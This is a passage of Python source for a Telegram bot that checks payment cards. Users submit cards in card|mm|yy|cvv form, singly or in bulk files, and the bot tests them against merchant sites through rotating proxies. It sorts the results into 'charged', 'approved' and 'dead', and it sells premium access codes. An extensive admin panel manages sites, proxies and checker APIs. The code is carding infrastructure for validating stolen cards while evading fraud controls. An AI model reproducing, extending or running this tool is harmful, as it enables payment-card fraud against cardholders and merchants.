        await f.write("-" * 70 + "\n")
        for r in results['charged']:
            raw = json.dumps(r.get('raw_response', {}))[:200]
            await f.write(f"{r['card']} | {r.get('gateway', 'Unknown')} | {r.get('price', '-')} | {r['message'][:100]} | {r.get('site', 'Unknown')} \n")
        await f.write("\n")

        await f.write(f"🔥 APPROVED ({len(results['approved'])}):\n")
        await f.write("-" * 70 + "\n")
        for r in results['approved']:
            raw = json.dumps(r.get('raw_response', {}))[:200]
            await f.write(f"{r['card']} | {r.get('gateway', 'Unknown')} | {r.get('price', '-')} | {r['message'][:100]} | {r.get('site', 'Unknown')} \n")
        await f.write("\n")

        await f.write(f"❌ DEAD ({len(results['dead'])}):\n")
        await f.write("-" * 70 + "\n")
        for r in results['dead']:
            raw = json.dumps(r.get('raw_response', {}))[:200]
            await f.write(f"{r['card']} | {r.get('gateway', 'Unknown')} | {r.get('price', '-')} | {r['message'][:100]} | {r.get('site', 'Unknown')} \n")

    await bot.send_message(user_id, premium_emoji(summary), file=filename, parse_mode='html')

    try:
        os.remove(filename)
    except:
        pass

bot = TelegramClient('checker_bot', API_ID, API_HASH).start(bot_token=BOT_TOKEN)

# ---------- ADMIN PANEL WITH THREE PAGES ----------
admin_state = {}
admin_actions = {}

def get_admin_keyboard(page=1):
    if page == 1:
        return [
            [Button.inline("➕ Add Premium", b"admin_addprem")],
            [Button.inline("➖ Remove Premium", b"admin_removeprem")],
            [Button.inline("📋 List Premium", b"admin_listprem")],
            [Button.inline("🔑 Generate Code", b"admin_gencode")],
            [Button.inline("📊 API Status", b"admin_apistatus")],
            [Button.inline("📢 Broadcast", b"admin_broadcast")],
            [Button.inline("👥 User List", b"admin_users")],
            [Button.inline("ℹ️ User Info", b"admin_userinfo")],
            [Button.inline("🔄 Reset Stats", b"admin_resetstats")],
            [Button.inline("➡️ Next Page", b"admin_page2")],
            [Button.inline("🔙 Back to Main", b"main_menu")]
        ]
    elif page == 2:
        return [
            [Button.inline("➕ Add Site", b"admin_addsite")],
            [Button.inline("➖ Remove Site", b"admin_rmsite")],
            [Button.inline("➕ Add Proxy", b"admin_addproxy")],
            [Button.inline("➖ Remove Proxy", b"admin_rmproxy")],
            [Button.inline("📋 View Codes", b"admin_codes")],
            [Button.inline("📊 System Stats", b"admin_sysstats")],
            [Button.inline("⬅️ Previous Page", b"admin_page1")],
            [Button.inline("➡️ Next Page", b"admin_page3")],
            [Button.inline("🔙 Back to Main", b"main_menu")]
        ]
    else:
        return [
            [Button.inline("🏆 Top Users", b"admin_topusers")],
            [Button.inline("🕒 Last Check", b"admin_lastcheck")],
            [Button.inline("📝 Set Plan", b"admin_setplan")],
            [Button.inline("🗑️ Delete User", b"admin_deleteuser")],
            [Button.inline("🚫 Ban User", b"admin_banuser")],
            [Button.inline("✅ Unban User", b"admin_unbanuser")],
            [Button.inline("📋 Banned List", b"admin_bannedlist")],
            [Button.inline("🔧 Maintenance", b"admin_maintenance")],
            [Button.inline("📊 Active Sessions", b"admin_activesessions")],
            [Button.inline("🛑 Stop All", b"admin_stopall")],
            [Button.inline("📈 Today Stats", b"admin_todaysstats")],
            [Button.inline("📥 Export CSV", b"admin_exportcsv")],
            [Button.inline("📤 Import Sites", b"admin_importsites")],
            [Button.inline("📤 Import Proxies", b"admin_importproxies")],
            [Button.inline("🧹 Clear Sites", b"admin_clearsites")],
            [Button.inline("🧹 Clear Proxies", b"admin_clearproxies")],
            [Button.inline("🔄 API Order", b"admin_apiorder")],
            [Button.inline("➕ Add API", b"admin_addapi")],
            [Button.inline("➖ Remove API", b"admin_removeapi")],
            [Button.inline("🔄 Reload Config", b"admin_reload")],
            [Button.inline("⬅️ Previous Page", b"admin_page2")],
            [Button.inline("🔙 Back to Main", b"main_menu")]
        ]

# ---------- BOT EVENT HANDLERS ----------
@bot.on(events.NewMessage(pattern='/start'))
async def start(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 <b>You are banned from using this bot.</b>"), parse_mode='html')
        return
    if is_maintenance() and not is_admin(user_id):
        await event.reply(premium_emoji("🔧 <b>Bot is under maintenance. Please try again later.</b>"), parse_mode='html')
        return
    
    try:
        sender = await event.get_sender()
        username = sender.username if sender.username else f"user_{user_id}"
    except:
        username = f"user_{user_id}"
    
    await create_user_if_not_exists(user_id, username)
    stats_text = await get_user_stats_text(user_id, username)
    
    # Validate image file before sending to prevent DocumentInvalidError
    is_valid_image = False
    if os.path.exists(WELCOME_IMAGE_PATH) and os.path.isfile(WELCOME_IMAGE_PATH):
        if os.path.getsize(WELCOME_IMAGE_PATH) > 0:
            is_valid_image = True
    
    try:
        if is_valid_image:
            await event.reply(
                premium_emoji(stats_text),
                file=WELCOME_IMAGE_PATH,
                buttons=get_main_menu_keyboard(),
                parse_mode='html'
            )
        else:
            await event.reply(
                premium_emoji(stats_text),
                buttons=get_main_menu_keyboard(),
                parse_mode='html'
            )
    except Exception as e:
        print(f"Error in start command: {e}")
        # Fallback to plain text without premium emojis if there's still an error
        try:
            await event.reply(
                stats_text,
                buttons=get_main_menu_keyboard(),
                parse_mode='html'
            )
        except:
            pass

@bot.on(events.CallbackQuery)
async def handle_menu_callback(event):
    user_id = event.sender_id
    data = event.data.decode('utf-8')
    
    if is_banned(user_id):
        await event.answer("🚫 You are banned.", alert=True)
        return
    if is_maintenance() and not is_admin(user_id):
        await event.answer("🔧 Maintenance mode.", alert=True)
        return

    try:
        sender = await event.get_sender()
        username = sender.username if sender.username else f"user_{user_id}"
    except:
        username = f"user_{user_id}"
    
    if data == "show_commands":
        commands_text = """✨━━━━━━━━━━━━━━━━━✨
💠 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗖𝗢𝗠𝗠𝗔𝗡𝗗𝗦
✨━━━━━━━━━━━━━━━━━✨

📋 𝗕𝗔𝗦𝗜𝗖 𝗖𝗢𝗠𝗠𝗔𝗡𝗗𝗦
├ <code>/start</code> - Show main menu
├ <code>/help</code> - Show help
├ <code>/profile</code> - View your profile
├ <code>/mysites</code> - View your sites
├ <code>/leaderboard</code> - View top users
├ <code>/feedback &lt;msg&gt;</code> - Send feedback
└ <code>/support</code> - Contact support

🌐 𝗦𝗜𝗧𝗘 𝗠𝗔𝗡𝗔𝗚𝗘𝗠𝗘𝗡𝗧
├ <code>/site domain</code> - Add a site
├ <code>/sitecheck</code> - Check all sites
└ <code>/rmsite url</code> - Remove a specific site

💳 𝗖𝗔𝗥𝗗 𝗖𝗛𝗘𝗖𝗞𝗜𝗡𝗚
├ <code>/cc card|mm|yy|cvv</code> - Check single card
├ <code>/chk</code> - Mass check (reply to .txt file)
└ <code>/mcancel</code> - Cancel mass check

🔌 𝗣𝗥𝗢𝘫𝗬 𝗠𝗔𝗡𝗔𝗚𝗘𝗠𝗘𝗡𝗧
├ <code>/proxy</code> - Check all proxies
├ <code>/addproxy</code> - Add proxies (one per line)
├ <code>/chkproxy proxy</code> - Check single proxy
├ <code>/rmproxy proxy</code> - Remove single proxy
├ <code>/rmproxyindex 1,2,3</code> - Remove by index
├ <code>/clearproxy</code> - Remove all proxies
└ <code>/getproxy</code> - Get all proxies

📝 𝗙𝗢𝗥𝗠𝗔𝗧𝗦
├ CC: <code>card|mm|yyyy|cvv</code>
└ Proxy: <code>ip:port</code> or <code>ip:port:user:pass</code>
✨━━━━━━━━━━━━━━━━━✨"""
        
        try:
            await event.edit(
                premium_emoji(commands_text),
                buttons=get_commands_keyboard(),
                parse_mode='html'
            )
        except Exception as e:
            print(f"Error editing to commands: {e}")
            await event.respond(
                premium_emoji(commands_text),
                buttons=get_commands_keyboard(),
                parse_mode='html'
            )
        await event.answer()
    
    elif data == "main_menu":
        stats_text = await get_user_stats_text(user_id, username)
        
        is_valid_image = False
        if os.path.exists(WELCOME_IMAGE_PATH) and os.path.isfile(WELCOME_IMAGE_PATH):
            if os.path.getsize(WELCOME_IMAGE_PATH) > 0:
                is_valid_image = True
        
        try:
            if is_valid_image:
                await event.delete()
                await event.respond(
                    premium_emoji(stats_text),
                    file=WELCOME_IMAGE_PATH,
                    buttons=get_main_menu_keyboard(),
                    parse_mode='html'
                )
            else:
                await event.edit(
                    premium_emoji(stats_text),
                    buttons=get_main_menu_keyboard(),
                    parse_mode='html'
                )
        except Exception as e:
            print(f"Error in main_menu callback: {e}")
            await event.respond(
                premium_emoji(stats_text),
                buttons=get_main_menu_keyboard(),
                parse_mode='html'
            )
        await event.answer()
    
    elif data == "refresh_stats":
        stats_text = await get_user_stats_text(user_id, username)
        
        is_valid_image = False
        if os.path.exists(WELCOME_IMAGE_PATH) and os.path.isfile(WELCOME_IMAGE_PATH):
            if os.path.getsize(WELCOME_IMAGE_PATH) > 0:
                is_valid_image = True
        
        try:
            if is_valid_image:
                await event.delete()
                await event.respond(
                    premium_emoji(stats_text),
                    file=WELCOME_IMAGE_PATH,
                    buttons=get_main_menu_keyboard(),
                    parse_mode='html'
                )
            else:
                await event.edit(
                    premium_emoji(stats_text),
                    buttons=get_main_menu_keyboard(),
                    parse_mode='html'
                )
        except Exception as e:
            print(f"Error in refresh_stats callback: {e}")
            await event.respond(
                premium_emoji(stats_text),
                buttons=get_main_menu_keyboard(),
                parse_mode='html'
            )
        await event.answer("🔄 Stats refreshed!")

    # ---------- ADMIN PANEL CALLBACKS ----------
    elif data.startswith("admin_"):
        if not is_admin(user_id):
            await event.answer("❌ Admin only", alert=True)
            return
        
        action = data.replace("admin_", "")
        
        try:
            if action == "page1":
                admin_state[user_id] = {'page': 1}
                await event.edit(
                    premium_emoji("👑 <b>Admin Panel - Page 1</b>"),
                    buttons=get_admin_keyboard(1),
                    parse_mode='html'
                )
            elif action == "page2":
                admin_state[user_id] = {'page': 2}
                await event.edit(
                    premium_emoji("👑 <b>Admin Panel - Page 2</b>"),
                    buttons=get_admin_keyboard(2),
                    parse_mode='html'
                )
            elif action == "page3":
                admin_state[user_id] = {'page': 3}
                await event.edit(
                    premium_emoji("👑 <b>Admin Panel - Page 3</b>"),
                    buttons=get_admin_keyboard(3),
                    parse_mode='html'
                )
            await event.answer()
        except Exception as e:
            print(f"Error in admin page navigation: {e}")
            await event.answer("Error navigating", alert=True)
            return

        if action == "addprem":
            admin_actions[user_id] = {'action': 'addpremium'}
            await event.edit(
                premium_emoji("✏️ Send me the user ID to add as premium."),
                buttons=[Button.inline("🔙 Cancel", b"admin_cancel")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "removeprem":
            admin_actions[user_id] = {'action': 'removepremium'}
            await event.edit(
                premium_emoji("✏️ Send me the user ID to remove from premium."),
                buttons=[Button.inline("🔙 Cancel", b"admin_cancel")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "listprem":
            premium_users = load_premium_users()
            if not premium_users:
                text = "📋 No premium users found."
            else:
                text = "📋 <b>Premium Users:</b>\n\n"
                for i, uid in enumerate(premium_users, 1):
                    text += f"{i}. <code>{uid}</code>\n"
            await event.edit(premium_emoji(text), buttons=[Button.inline("🔙 Back", b"admin_back")], parse_mode='html')
            await event.answer()
        elif action == "gencode":
            await event.edit(
                premium_emoji("🔑 Choose the plan for the new code:"),
                buttons=[
                    [Button.inline("7 Days", b"admin_gen_7d")],
                    [Button.inline("30 Days", b"admin_gen_30d")],
                    [Button.inline("Unlimited", b"admin_gen_unlimited")],
                    [Button.inline("🔙 Cancel", b"admin_cancel")]
                ],
                parse_mode='html'
            )
            await event.answer()
        elif action.startswith("gen_"):
            plan = action.replace("gen_", "")
            if plan in ['7d', '30d', 'unlimited']:
                code = generate_code(plan)
                await event.edit(
                    premium_emoji(f"✅ <b>Code Generated!</b>\n\n<code>{code}</code>\n\nPlan: <b>{plan}</b>"),
                    buttons=[Button.inline("🔙 Back", b"admin_back")],
                    parse_mode='html'
                )
                await event.answer()
        elif action == "apistatus":
            statuses = []
            for url in CHECKER_API_URLS:
                ok = await check_api_health(url)
                statuses.append(f"{url}: {'✅ Alive' if ok else '❌ Dead'}")
            text = "📊 <b>API Status</b>\n\n" + "\n".join(statuses)
            await event.edit(premium_emoji(text), buttons=[Button.inline("🔙 Back", b"admin_back")], parse_mode='html')
            await event.answer()
        elif action == "cancel":
            if user_id in admin_actions:
                del admin_actions[user_id]
            await event.edit(premium_emoji("❌ Cancelled."), buttons=[Button.inline("🔙 Back", b"admin_back")], parse_mode='html')
            await event.answer()
        elif action == "back":
            admin_state[user_id] = {'page': 1}
            await event.edit(
                premium_emoji("👑 <b>Admin Panel - Page 1</b>"),
                buttons=get_admin_keyboard(1),
                parse_mode='html'
            )
            await event.answer()

        elif action == "broadcast":
            admin_actions[user_id] = {'action': 'broadcast'}
            await event.edit(
                premium_emoji("📢 Send the message you want to broadcast to all users."),
                buttons=[Button.inline("🔙 Cancel", b"admin_cancel")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "users":
            user_files = [f for f in os.listdir('.') if f.startswith('user_') and f.endswith('.json')]
            user_ids = [f.replace('user_','').replace('.json','') for f in user_files]
            if not user_ids:
                text = "📋 No registered users."
            else:
                text = f"📋 <b>Total Users:</b> {len(user_ids)}\n\n"
                text += "\n".join([f"• <code>{uid}</code>" for uid in user_ids[:50]])
                if len(user_ids) > 50:
                    text += f"\n... and {len(user_ids)-50} more."
            await event.edit(premium_emoji(text), buttons=[Button.inline("🔙 Back", b"admin_back")], parse_mode='html')
            await event.answer()
        elif action == "userinfo":
            admin_actions[user_id] = {'action': 'userinfo'}
            await event.edit(
                premium_emoji("ℹ️ Send me the user ID to get info."),
                buttons=[Button.inline("🔙 Cancel", b"admin_cancel")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "resetstats":
            admin_actions[user_id] = {'action': 'resetstats'}
            await event.edit(
                premium_emoji("🔄 Send me the user ID to reset stats."),
                buttons=[Button.inline("🔙 Cancel", b"admin_cancel")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "addsite":
            admin_actions[user_id] = {'action': 'addsite'}
            await event.edit(
                premium_emoji("➕ Send me the site URL to add."),
                buttons=[Button.inline("🔙 Cancel", b"admin_cancel")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "rmsite":
            admin_actions[user_id] = {'action': 'rmsite'}
            await event.edit(
                premium_emoji("➖ Send me the site URL to remove."),
                buttons=[Button.inline("🔙 Cancel", b"admin_cancel")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "addproxy":
            admin_actions[user_id] = {'action': 'addproxy'}
            await event.edit(
                premium_emoji("➕ Send me proxies (one per line) to add."),
                buttons=[Button.inline("🔙 Cancel", b"admin_cancel")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "rmproxy":
            admin_actions[user_id] = {'action': 'rmproxy'}
            await event.edit(
                premium_emoji("➖ Send me the proxy to remove."),
                buttons=[Button.inline("🔙 Cancel", b"admin_cancel")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "codes":
            codes = load_codes()
            if not codes:
                text = "📋 No codes generated yet."
            else:
                text = "📋 <b>Generated Codes</b>\n\n"
                for code, info in list(codes.items())[:50]:
                    used = "✅ Used" if info['used'] else "❌ Unused"
                    by = f" by {info['used_by']}" if info['used'] else ""
                    text += f"• <code>{code}</code> - {info['plan']} - {used}{by}\n"
                if len(codes) > 50:
                    text += f"\n... and {len(codes)-50} more."
            await event.edit(premium_emoji(text), buttons=[Button.inline("🔙 Back", b"admin_back")], parse_mode='html')
            await event.answer()
        elif action == "sysstats":
            user_files = [f for f in os.listdir('.') if f.startswith('user_') and f.endswith('.json')]
            total_users = len(user_files)
            total_checks = 0
            total_hits = 0
            for fname in user_files:
                with open(fname, 'r') as f:
                    data = json.load(f)
                    total_checks += data.get('total_checks', 0)
                    total_hits += data.get('successful_checks', 0)
            sites_count = len(load_sites())
            proxies_count = len(load_proxies())
            premium_count = len(load_premium_users())
            text = f"""📊 <b>System Statistics</b>

👥 Total Users: {total_users}
⭐ Premium Users: {premium_count}
💳 Total Checks: {total_checks}
💥 Total Hits: {total_hits}
🌐 Sites: {sites_count}
🔌 Proxies: {proxies_count}
🔄 Uptime: Bot is running"""
            await event.edit(premium_emoji(text), buttons=[Button.inline("🔙 Back", b"admin_back")], parse_mode='html')
            await event.answer()

        # PAGE 3 ACTIONS
        elif action == "topusers":
            top = await get_leaderboard()
            if not top:
                text = "No users yet."
            else:
                text = "✨━━━━━━━━━━━━━━━━━✨\n"
                text += "🏆 𝗧𝗢𝗣 𝟭𝟬 𝗨𝗦𝗘𝗥𝗦\n"
                text += "✨━━━━━━━━━━━━━━━━━✨\n\n"
                medals = ["🥇", "🥈", "🥉"]
                for i, (uid, username, checks, hits, premium, plan) in enumerate(top, 1):
                    medal = medals[i-1] if i <= 3 else f"{i}."
                    text += f"{medal} <code>{username}</code> {premium}\n"
                    text += f"   📊 Checks: {checks} | 💥 Hits: {hits}\n"
                    text += f"   📋 Plan: {plan}\n\n"
            await event.edit(premium_emoji(text), buttons=[Button.inline("🔙 Back", b"admin_back")], parse_mode='html')
            await event.answer()
        elif action == "lastcheck":
            admin_actions[user_id] = {'action': 'lastcheck'}
            await event.edit(
                premium_emoji("🕒 Send me the user ID to see their last check time."),
                buttons=[Button.inline("🔙 Cancel", b"admin_cancel")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "setplan":
            admin_actions[user_id] = {'action': 'setplan'}
            await event.edit(
                premium_emoji("📝 Send me: <code>user_id plan</code>\nPlans: <code>7d, 30d, unlimited</code>"),
                buttons=[Button.inline("🔙 Cancel", b"admin_cancel")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "deleteuser":
            admin_actions[user_id] = {'action': 'deleteuser'}
            await event.edit(
                premium_emoji("🗑️ Send me the user ID to delete."),
                buttons=[Button.inline("🔙 Cancel", b"admin_cancel")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "banuser":
            admin_actions[user_id] = {'action': 'banuser'}
            await event.edit(
                premium_emoji("🚫 Send me the user ID to ban."),
                buttons=[Button.inline("🔙 Cancel", b"admin_cancel")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "unbanuser":
            admin_actions[user_id] = {'action': 'unbanuser'}
            await event.edit(
                premium_emoji("✅ Send me the user ID to unban."),
                buttons=[Button.inline("🔙 Cancel", b"admin_cancel")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "bannedlist":
            banned = get_file_lines(BANNED_FILE)
            if not banned:
                text = "📋 No banned users."
            else:
                text = "📋 <b>Banned Users</b>\n\n" + "\n".join([f"• <code>{uid}</code>" for uid in banned])
            await event.edit(premium_emoji(text), buttons=[Button.inline("🔙 Back", b"admin_back")], parse_mode='html')
            await event.answer()
        elif action == "maintenance":
            mode = toggle_maintenance()
            await event.edit(
                premium_emoji(f"🔧 Maintenance mode is now {'ON' if mode else 'OFF'}."),
                buttons=[Button.inline("🔙 Back", b"admin_back")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "activesessions":
            if not active_sessions:
                text = "📊 No active mass check sessions."
            else:
                text = "📊 <b>Active Sessions</b>\n\n"
                for key in active_sessions:
                    text += f"• {key}\n"
            await event.edit(premium_emoji(text), buttons=[Button.inline("🔙 Back", b"admin_back")], parse_mode='html')
            await event.answer()
        elif action == "stopall":
            count = len(active_sessions)
            active_sessions.clear()
            await event.edit(premium_emoji(f"🛑 Stopped all {count} active sessions."), buttons=[Button.inline("🔙 Back", b"admin_back")], parse_mode='html')
            await event.answer()
        elif action == "todaysstats":
            today = datetime.now().date().isoformat()
            total_checks_today = 0
            total_hits_today = 0
            user_files = [f for f in os.listdir('.') if f.startswith('user_') and f.endswith('.json')]
            for fname in user_files:
                with open(fname, 'r') as f:
                    data = json.load(f)
                    if data.get('last_check_date') == today:
                        total_checks_today += data.get('daily_checks', 0)
                        total_hits_today += data.get('successful_checks', 0)
            text = f"📈 <b>Today's Statistics</b>\n\nChecks: {total_checks_today}\nHits: {total_hits_today}"
            await event.edit(premium_emoji(text), buttons=[Button.inline("🔙 Back", b"admin_back")], parse_mode='html')
            await event.answer()
        elif action == "exportcsv":
            csv_file = f"users_export_{datetime.now().strftime('%Y%m%d_%H%M%S')}.csv"
            user_files = [f for f in os.listdir('.') if f.startswith('user_') and f.endswith('.json')]
            with open(csv_file, 'w', newline='') as f:
                writer = csv.writer(f)
                writer.writerow(['User ID', 'Username', 'Plan', 'Expiry', 'Total Checks', 'Hits', 'Registered', 'Last Check'])
                for fname in user_files:
                    with open(fname, 'r') as uf:
                        data = json.load(uf)
                        writer.writerow([
                            data.get('user_id'),
                            data.get('username', ''),
                            data.get('plan', 'free'),
                            data.get('plan_expiry', ''),
                            data.get('total_checks', 0),
                            data.get('successful_checks', 0),
                            data.get('registered_at', ''),
                            data.get('last_check_date', '')
                        ])
            await event.edit(
                premium_emoji("📥 CSV export ready."),
                file=csv_file,
                buttons=[Button.inline("🔙 Back", b"admin_back")],
                parse_mode='html'
            )
            os.remove(csv_file)
            await event.answer()
        elif action == "importsites":
            admin_actions[user_id] = {'action': 'importsites'}
            await event.edit(
                premium_emoji("📤 Reply to this message with a .txt file containing sites."),
                buttons=[Button.inline("🔙 Cancel", b"admin_cancel")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "importproxies":
            admin_actions[user_id] = {'action': 'importproxies'}
            await event.edit(
                premium_emoji("📤 Reply to this message with a .txt file containing proxies."),
                buttons=[Button.inline("🔙 Cancel", b"admin_cancel")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "clearsites":
            sites = load_sites()
            if not sites:
                await event.edit(premium_emoji("❌ No sites to clear."), buttons=[Button.inline("🔙 Back", b"admin_back")], parse_mode='html')
            else:
                save_sites([])
                await event.edit(premium_emoji(f"🧹 Cleared {len(sites)} sites."), buttons=[Button.inline("🔙 Back", b"admin_back")], parse_mode='html')
            await event.answer()
        elif action == "clearproxies":
            proxies = load_proxies()
            if not proxies:
                await event.edit(premium_emoji("❌ No proxies to clear."), buttons=[Button.inline("🔙 Back", b"admin_back")], parse_mode='html')
            else:
                save_proxies([])
                await event.edit(premium_emoji(f"🧹 Cleared {len(proxies)} proxies."), buttons=[Button.inline("🔙 Back", b"admin_back")], parse_mode='html')
            await event.answer()
        elif action == "apiorder":
            if len(CHECKER_API_URLS) > 1:
                first = CHECKER_API_URLS.pop(0)
                CHECKER_API_URLS.append(first)
                await event.edit(premium_emoji(f"🔄 API order changed. First: {CHECKER_API_URLS[0]}"), buttons=[Button.inline("🔙 Back", b"admin_back")], parse_mode='html')
            else:
                await event.edit(premium_emoji("❌ Only one API, cannot reorder."), buttons=[Button.inline("🔙 Back", b"admin_back")], parse_mode='html')
            await event.answer()
        elif action == "addapi":
            admin_actions[user_id] = {'action': 'addapi'}
            await event.edit(
                premium_emoji("➕ Send the new API URL."),
                buttons=[Button.inline("🔙 Cancel", b"admin_cancel")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "removeapi":
            text = "📋 <b>Current APIs</b>\n\n"
            for i, url in enumerate(CHECKER_API_URLS):
                text += f"{i+1}. {url}\n"
            text += "\nSend the number of the API to remove."
            admin_actions[user_id] = {'action': 'removeapi'}
            await event.edit(
                premium_emoji(text),
                buttons=[Button.inline("🔙 Cancel", b"admin_cancel")],
                parse_mode='html'
            )
            await event.answer()
        elif action == "reload":
            await event.edit(premium_emoji("🔄 Configuration reloaded."), buttons=[Button.inline("🔙 Back", b"admin_back")], parse_mode='html')
            await event.answer()

# ---------- HANDLE ADMIN INPUT ----------
@bot.on(events.NewMessage)
async def handle_admin_input(event):
    user_id = event.sender_id
    
    # Simple direct file import for admins
    if is_admin(user_id) and event.message.file and event.message.file.name:
        if event.message.file.name.endswith('.txt'):
            file_path = await event.message.download_media()
            async with aiofiles.open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                content = await f.read()
            lines = [line.strip() for line in content.split('\n') if line.strip()]
            os.remove(file_path)
            
            # Auto-detect if it's sites or proxies
            first_line = lines[0].lower()
            is_proxy = False
            # If it has more than one colon or a colon but doesn't start with http, it's likely a proxy (ip:port or user:pass:ip:port)
            if ':' in first_line:
                if not first_line.startswith('http'):
                    is_proxy = True
                elif first_line.count(':') > 1: # http://site.com:80
                    is_proxy = True

            if not is_proxy and ('.' in first_line or first_line.startswith('http')):
                current = load_sites()
                added = 0
                for s in lines:
                    s = s.replace('https://','').replace('http://','').rstrip('/')
                    if s not in current:
                        current.append(s)
                        added += 1
                save_sites(current)
                await event.reply(premium_emoji(f"✅ Automatically detected and imported {added} sites."), parse_mode='html')
                return
            elif is_proxy:
                current = load_proxies()
                added = 0
                for p in lines:
                    if p not in current:
                        current.append(p)
                        added += 1
                save_proxies(current)
                await event.reply(premium_emoji(f"✅ Automatically detected and imported {added} proxies."), parse_mode='html')
                return

    if user_id in admin_actions:
        action_data = admin_actions[user_id]
        action = action_data.get('action')
        
        # Handle file imports
        if action in ['importsites', 'importproxies']:
            if not event.message.file or not event.message.file.name.endswith('.txt'):
                await event.reply(premium_emoji("❌ Please send a .txt file."), parse_mode='html')
                return
            file_path = await event.message.download_media()
            async with aiofiles.open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                content = await f.read()
            lines = [line.strip() for line in content.split('\n') if line.strip()]
            os.remove(file_path)
            
            if action == 'importsites':
                current = load_sites()
                added = 0
                for s in lines:
                    if s not in current:
                        current.append(s)
                        added += 1
                save_sites(current)
                await event.reply(premium_emoji(f"✅ Imported {added} sites."), parse_mode='html')
            else:
                current = load_proxies()
                added = 0
                for p in lines:
                    if p not in current:
                        current.append(p)
                        added += 1
                save_proxies(current)
                await event.reply(premium_emoji(f"✅ Imported {added} proxies."), parse_mode='html')
            del admin_actions[user_id]
            return

        text = event.message.text.strip()
        
        if action == 'addpremium':
            if not text.isdigit():
                await event.reply(premium_emoji("❌ Invalid user ID."), parse_mode='html')
                return
            target = text
            premium_users = load_premium_users()
            if target in premium_users:
                await event.reply(premium_emoji(f"⚠️ User {target} already premium."), parse_mode='html')
            else:
                with open(PREMIUM_FILE, 'a') as f:
                    f.write(f"{target}\n")
                await event.reply(premium_emoji(f"✅ User {target} added to premium."), parse_mode='html')
            del admin_actions[user_id]
        
        elif action == 'removepremium':
            if not text.isdigit():
                await event.reply(premium_emoji("❌ Invalid user ID."), parse_mode='html')
                return
            target = text
            premium_users = load_premium_users()
            if target not in premium_users:
                await event.reply(premium_emoji(f"⚠️ User {target} not premium."), parse_mode='html')
            else:
                new_premium = [u for u in premium_users if u != target]
                with open(PREMIUM_FILE, 'w') as f:
                    for u in new_premium:
                        f.write(f"{u}\n")
                await event.reply(premium_emoji(f"✅ User {target} removed from premium."), parse_mode='html')
            del admin_actions[user_id]
        
        elif action == 'broadcast':
            user_files = [f for f in os.listdir('.') if f.startswith('user_') and f.endswith('.json')]
            user_ids = [f.replace('user_','').replace('.json','') for f in user_files]
            count = 0
            for uid in user_ids:
                try:
                    await bot.send_message(int(uid), premium_emoji(f"📢 <b>Broadcast from Admin</b>\n\n{text}"), parse_mode='html')
                    count += 1
                    await asyncio.sleep(0.1)
                except:
                    pass
            await event.reply(premium_emoji(f"✅ Broadcast sent to {count} users."), parse_mode='html')
            del admin_actions[user_id]
        
        elif action == 'userinfo':
            if not text.isdigit():
                await event.reply(premium_emoji("❌ Invalid user ID."), parse_mode='html')
                return
            uid = int(text)
            user_file = f"user_{uid}.json"
            if not os.path.exists(user_file):
                await event.reply(premium_emoji(f"❌ User {uid} not found."), parse_mode='html')
            else:
                with open(user_file, 'r') as f:
                    data = json.load(f)
                plan = data.get('plan', 'free')
                expiry = data.get('plan_expiry', 'N/A')
                total = data.get('total_checks', 0)
                hits = data.get('successful_checks', 0)
                reg = data.get('registered_at', 'N/A')[:10]
                prem = "✅" if str(uid) in load_premium_users() else "❌"
                last_check = data.get('last_check_date', 'Never')
                text_out = f"""ℹ️ <b>User Info</b>

🆔 User ID: <code>{uid}</code>
⭐ Premium: {prem}
📋 Plan: {plan}
⏳ Expiry: {expiry}
💳 Total Checks: {total}
💥 Hits: {hits}
📅 Registered: {reg}
🕒 Last Check: {last_check}"""
                await event.reply(premium_emoji(text_out), parse_mode='html')
            del admin_actions[user_id]
        
        elif action == 'resetstats':
            if not text.isdigit():
                await event.reply(premium_emoji("❌ Invalid user ID."), parse_mode='html')
                return
            uid = int(text)
            user_file = f"user_{uid}.json"
            if not os.path.exists(user_file):
                await event.reply(premium_emoji(f"❌ User {uid} not found."), parse_mode='html')
            else:
                with open(user_file, 'r') as f:
                    data = json.load(f)
                data['total_checks'] = 0
                data['successful_checks'] = 0
                with open(user_file, 'w') as f:
                    json.dump(data, f, indent=2)
                await event.reply(premium_emoji(f"✅ Stats reset for user {uid}."), parse_mode='html')
            del admin_actions[user_id]
        
        elif action == 'addsite':
            site = text.replace('https://','').replace('http://','').rstrip('/')
            sites = load_sites()
            if site in sites:
                await event.reply(premium_emoji(f"⚠️ Site {site} already exists."), parse_mode='html')
            else:
                proxies = load_proxies()
                if not proxies:
                    await event.reply(premium_emoji("❌ No proxies to test site."), parse_mode='html')
                else:
                    proxy = random.choice(proxies)
                    result = await test_site(site, proxy)
                    if result['status'] == 'alive':
                        with open(SITES_FILE, 'a') as f:
                            f.write(f"{site}\n")
                        await event.reply(premium_emoji(f"✅ Site {site} added."), parse_mode='html')
                    else:
                        await event.reply(premium_emoji(f"❌ Site {site} appears dead."), parse_mode='html')
            del admin_actions[user_id]
        
        elif action == 'rmsite':
            site = text.replace('https://','').replace('http://','').rstrip('/')
            sites = load_sites()
            if site not in sites:
                await event.reply(premium_emoji(f"❌ Site {site} not found."), parse_mode='html')
            else:
                new_sites = [s for s in sites if s != site]
                save_sites(new_sites)
                await event.reply(premium_emoji(f"✅ Site {site} removed."), parse_mode='html')
            del admin_actions[user_id]
        
        elif action == 'addproxy':
            proxies = [p.strip() for p in text.split('\n') if p.strip()]
            if not proxies:
